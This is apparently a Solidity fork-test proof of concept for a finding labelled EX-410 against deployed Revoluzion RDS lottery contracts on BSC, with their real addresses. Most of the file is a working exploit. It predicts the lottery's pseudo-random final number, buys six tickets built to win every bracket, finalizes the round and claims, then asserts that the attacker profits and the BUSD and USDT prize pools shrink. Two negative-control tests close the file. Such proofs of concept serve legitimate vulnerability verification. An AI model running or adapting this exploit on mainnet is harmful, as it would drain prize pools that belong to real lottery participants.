// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

// Fresh-pin fork verification for EX-410 (Revoluzion RDS, BSC chain id 56).
// Pinned at block 142,311,845 (2026-12-30T05:28:51Z); read-only simulation.
// No forge-std dependency; minimal Vm cheatcodes + deployed ABIs.

interface Vm {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function prank(address msgSender, address txOrigin) external;
    function startPrank(address msgSender, address txOrigin) external;
    function stopPrank() external;
    function store(address target, bytes32 slot, bytes32 value) external;
    function warp(uint256 newTimestamp) external;
    function roll(uint256 newHeight) external;
    function envOr(string calldata name, string calldata defaultValue) external view returns (string memory);
}

library Console {
    address constant CONSOLE = 0x000000000000000000636F6e736F6c652e6c6f67;
    function log(string memory s, uint256 v) internal view {
        (bool ok,) = CONSOLE.staticcall(abi.encodeWithSignature("log(string,uint256)", s, v));
        ok;
    }
    function log(string memory s, string memory v) internal view {
        (bool ok,) = CONSOLE.staticcall(abi.encodeWithSignature("log(string,string)", s, v));
        ok;
    }
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
}

interface IRandomNumberGenerator {
    function keyHash() external view returns (bytes32);
    function viewLatestLotteryId() external view returns (uint256);
    function viewRandomResult() external view returns (uint32);
    function getRandomNumber(uint256 theSeed) external;
}

struct Lottery {
    uint8 status;
    uint256 startTime;
    uint256 endTime;
    uint256 priceTicketInToken;
    uint256 discountDivisor;
    uint256[6] rewardsBreakdown;
    uint256 treasuryFee;
    uint256[6] tokenPerBracket;
    uint256[6] countWinnersPerBracket;
    uint256 firstTicketId;
    uint256 firstTicketIdNextLottery;
    uint256 amountCollectedInToken;
    uint32 finalNumber;
}

interface IRevoluzionRDS {
    function currentLotteryId() external view returns (uint256);
    function currentTicketId() external view returns (uint256);
    function lotteryToken() external view returns (address);
    function randomGenerator() external view returns (address);
    function userInitiateLotteryFinalize(uint256 idLottery) external;
    function buyTickets(uint256 idLottery, uint32[] calldata ticketNumbers) external;
    function claimTickets(uint256 idLottery, uint256[] calldata idsTicket, uint32[] calldata brackets) external;
    function viewLottery(uint256 idLottery) external view returns (Lottery memory);
}

contract ContractBuyer {
    function attemptBuy(address rds, uint256 id, uint32[] calldata nums) external {
        IRevoluzionRDS(rds).buyTickets(id, nums);
    }
}

contract RevoluzionRdsFresh {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    uint256 constant PIN = 142311845;

    address constant RDS_BUSD = 0xD4D1966740Dce06C0d1ca5C542e134BFB14062c8;
    address constant RNG_BUSD = 0x43dA1e5efb255e6323Ba2C17F57304A434d25071;
    address constant BUSD = 0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56;

    address constant RDS_USDT = 0x2e1C15023B53B2e9C3d22ee7f3AB4Fa33a10d369;
    address constant RNG_USDT = 0x35133F6cC40c9A0eEA87DA2B170b10C5E7e919ff;
    address constant USDT = 0x55d398326f99059fF775485246999027B3197955;

    address constant ATTACKER = address(0xBEEF);

    function setUp() public {
        string memory rpc = vm.envOr("BSC_RPC", string("https://bsc-rpc.publicnode.com"));
        vm.createSelectFork(rpc, PIN);
    }

    function _predictFinal(bytes32 keyHash, uint256 idLottery, uint256 ticketIdAtClose) internal pure returns (uint32) {
        uint256 seed = uint256(keccak256(abi.encodePacked(idLottery, ticketIdAtClose)));
        bytes32 requestId = keccak256(abi.encodePacked(keyHash, seed));
        return uint32(1_000_000 + (uint256(requestId) % 1_000_000));
    }

    function _digits(uint256 j) internal pure returns (uint256) {
        uint256 d = 1;
        for (uint256 i = 0; i < j; i++) d *= 10;
        return d;
    }

    function _buildTickets(uint32 finalNumber) internal pure returns (uint32[] memory nums, bool ok) {
        nums = new uint32[](6);
        for (uint256 j = 0; j < 6; j++) {
            if (j == 5) { nums[j] = finalNumber; continue; }
            uint256 mod = _digits(j + 1);
            uint256 suffix = uint256(finalNumber) % mod;
            uint256 d = (uint256(finalNumber) / mod) % 10;
            uint32 candidate = 0;
            bool found = false;
            for (uint256 step = 1; step <= 9; step++) {
                uint256 diff = (d + step) % 10;
                uint256 n = 1_000_000 + diff * mod + suffix;
                if (n < 1_000_000 || n > 1_999_999) continue;
                bool dup = false;
                for (uint256 k = 0; k < j; k++) { if (nums[k] == uint32(n)) dup = true; }
                if (!dup) { candidate = uint32(n); found = true; break; }
            }
            if (!found) return (nums, false);
            nums[j] = candidate;
        }
        ok = true;
    }

    function _runLeg(string memory tag, address rdsAddr, address rngAddr, address token, uint256 expectedId, uint256 expectedTicketId, uint256 fund) internal {
        Console.log(string.concat(tag, "_forkBlock"), block.number);
        Console.log(string.concat(tag, "_forkTimestamp"), block.timestamp);
        IRevoluzionRDS rds = IRevoluzionRDS(rdsAddr);
        IRandomNumberGenerator rng = IRandomNumberGenerator(rngAddr);
        require(rds.currentLotteryId() == expectedId, "unexpected lottery id");
        require(rds.currentTicketId() == expectedTicketId, "unexpected ticket id");
        uint256 poolBefore = IERC20(token).balanceOf(rdsAddr);
        Console.log(string.concat(tag, "_poolBefore"), poolBefore);

        bytes32 balSlot = keccak256(abi.encode(ATTACKER, uint256(1)));
        vm.store(token, balSlot, bytes32(fund));
        require(IERC20(token).balanceOf(ATTACKER) == fund, "funding failed");

        vm.startPrank(ATTACKER, ATTACKER);
        uint256 g0 = gasleft();
        rds.userInitiateLotteryFinalize(expectedId);
        uint256 gFinalize1 = g0 - gasleft();
        uint256 newId = expectedId + 1;
        require(rds.currentLotteryId() == newId, "next round not open");
        uint32 roundClosedFinal = rng.viewRandomResult();
        Console.log(string.concat(tag, "_closedRoundFinal"), roundClosedFinal);
        Console.log(string.concat(tag, "_finalize1_gas"), gFinalize1);

        uint256 roundCollected = rds.viewLottery(newId).amountCollectedInToken;
        Console.log(string.concat(tag, "_nextRoundCollected"), roundCollected);
        uint256 postBuyTicketId = expectedTicketId + 6;
        uint32 predicted = _predictFinal(rng.keyHash(), newId, postBuyTicketId);
        Console.log(string.concat(tag, "_predictedFinal"), predicted);
        (uint32[] memory nums, bool ok) = _buildTickets(predicted);
        require(ok, "ticket build failed");

        IERC20(token).approve(rdsAddr, type(uint256).max);
        uint256 balBeforeBuy = IERC20(token).balanceOf(ATTACKER);
        g0 = gasleft();
        rds.buyTickets(newId, nums);
        uint256 gBuy = g0 - gasleft();
        uint256 ticketCost = balBeforeBuy - IERC20(token).balanceOf(ATTACKER);
        require(rds.currentTicketId() == postBuyTicketId, "ticket id prediction off");
        Console.log(string.concat(tag, "_ticketCost"), ticketCost);
        Console.log(string.concat(tag, "_buy_gas"), gBuy);

        uint256 endTime = rds.viewLottery(newId).endTime;
        Console.log(string.concat(tag, "_endTime"), endTime);
        vm.warp(endTime + 1);
        vm.roll(block.number + 1);
        g0 = gasleft();
        rds.userInitiateLotteryFinalize(newId);
        uint256 gFinalize2 = g0 - gasleft();
        require(rds.viewLottery(newId).status == 3, "not Claimable");
        require(rds.viewLottery(newId).finalNumber == predicted, "prediction mismatch");
        require(rng.viewRandomResult() == predicted, "rng mismatch");
        Console.log(string.concat(tag, "_finalize2_gas"), gFinalize2);

        uint256[] memory ids = new uint256[](6);
        uint32[] memory brackets = new uint32[](6);
        for (uint256 i = 0; i < 6; i++) { ids[i] = expectedTicketId + i; brackets[i] = uint32(i); }
        uint256 balBeforeClaim = IERC20(token).balanceOf(ATTACKER);
        g0 = gasleft();
        rds.claimTickets(newId, ids, brackets);
        uint256 gClaim = g0 - gasleft();
        uint256 payout = IERC20(token).balanceOf(ATTACKER) - balBeforeClaim;
        uint256 finalBal = IERC20(token).balanceOf(ATTACKER);
        uint256 poolAfter = IERC20(token).balanceOf(rdsAddr);
        vm.stopPrank();

        Console.log(string.concat(tag, "_claim_gas"), gClaim);
        Console.log(string.concat(tag, "_payout"), payout);
        Console.log(string.concat(tag, "_netProfit"), finalBal - fund);
        Console.log(string.concat(tag, "_poolAfter"), poolAfter);
        require(payout > ticketCost, "not profitable");
        require(finalBal > fund, "net loss");
        require(poolAfter < poolBefore, "pool did not decrease");
    }

    function test_exploit_BUSD_fresh() public {
        _runLeg("BUSD", RDS_BUSD, RNG_BUSD, BUSD, 9, 17, 100 ether);
    }

    function test_exploit_USDT_fresh() public {
        _runLeg("USDT", RDS_USDT, RNG_USDT, USDT, 4, 51, 100 ether);
    }

    function test_negative_control_contractBuyer_reverts() public {
        // Permissionless finalize works from a contract; buyTickets must revert for contract caller.
        vm.prank(address(this), address(this));
        IRevoluzionRDS(RDS_BUSD).userInitiateLotteryFinalize(9);
        require(IRevoluzionRDS(RDS_BUSD).currentLotteryId() == 10, "round 10 not open");
        uint32[] memory nums = new uint32[](1);
        nums[0] = 1_234_567;
        ContractBuyer cb = new ContractBuyer();
        (bool ok, bytes memory ret) = address(cb).call(
            abi.encodeWithSelector(ContractBuyer.attemptBuy.selector, RDS_BUSD, uint256(10), nums)
        );
        require(!ok, "contract buyer unexpectedly succeeded");
        Console.log("negative_contractBuyer_reverted", ok ? 0 : 1);
        // Decode revert reason "Contract not allowed"
        Console.log("negative_revert_data_len", ret.length);
    }

    function test_negative_control_buyAfterEndTime_reverts() public {
        vm.prank(ATTACKER, ATTACKER);
        IRevoluzionRDS(RDS_BUSD).userInitiateLotteryFinalize(9);
        uint256 endTime = IRevoluzionRDS(RDS_BUSD).viewLottery(10).endTime;
        vm.warp(endTime + 1);
        uint32[] memory nums = new uint32[](1);
        nums[0] = 1_234_567;
        vm.prank(ATTACKER, ATTACKER);
        (bool ok,) = RDS_BUSD.call(abi.encodeWithSelector(IRevoluzionRDS.buyTickets.selector, uint256(10), nums));
        require(!ok, "buy after endTime unexpectedly succeeded");
        Console.log("negative_buyAfterEnd_reverted", ok ? 0 : 1);
    }
}
